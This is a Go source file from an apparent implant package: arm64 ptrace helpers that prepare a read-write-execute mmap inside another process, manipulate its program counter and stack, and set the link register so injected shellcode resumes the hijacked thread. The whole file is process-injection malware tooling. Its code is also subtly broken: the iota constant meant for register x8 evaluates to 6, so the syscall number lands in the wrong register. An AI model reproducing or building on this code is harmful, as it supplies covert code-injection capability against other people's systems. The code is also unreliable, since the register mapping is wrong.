//go:build linux && arm64
// +build linux,arm64

package implant

import "syscall"

// arm64 register indices in PtraceRegs.Regs[]
const (
	regX0 = iota // return value / arg 0
	regX1        // arg 1
	regX2        // arg 2
	regX3        // arg 3
	regX4        // arg 4
	regX5        // arg 5
	regX8        // syscall number
)

func setMmapRegsArch(regs *syscall.PtraceRegs, size uint64) {
	regs.Regs[regX8] = 222 // __NR_mmap on aarch64
	regs.Regs[0] = 0       // addr = NULL
	regs.Regs[1] = size
	regs.Regs[2] = 7        // PROT_READ|PROT_WRITE|PROT_EXEC
	regs.Regs[3] = 0x22     // MAP_PRIVATE|MAP_ANONYMOUS
	regs.Regs[4] = ^uint64(0) // fd = -1
	regs.Regs[5] = 0        // offset = 0
}

func getRetRegArch(regs *syscall.PtraceRegs) uint64 {
	return regs.Regs[0] // x0
}

func getPCRegArch(regs *syscall.PtraceRegs) uint64 {
	return regs.Pc
}

func setPCRegArch(regs *syscall.PtraceRegs, val uint64) {
	regs.Pc = val
}

func getSPRegArch(regs *syscall.PtraceRegs) uint64 {
	return regs.Sp
}

func setSPRegArch(regs *syscall.PtraceRegs, val uint64) {
	regs.Sp = val
}

// prepareReturnArch points LR at the interrupted PC so shellcode that
// returns resumes the hijacked thread instead of crashing.
func prepareReturnArch(pid int, regs *syscall.PtraceRegs, origPC uint64) error {
	_ = pid
	regs.Regs[30] = origPC // x30 = LR
	return nil
}
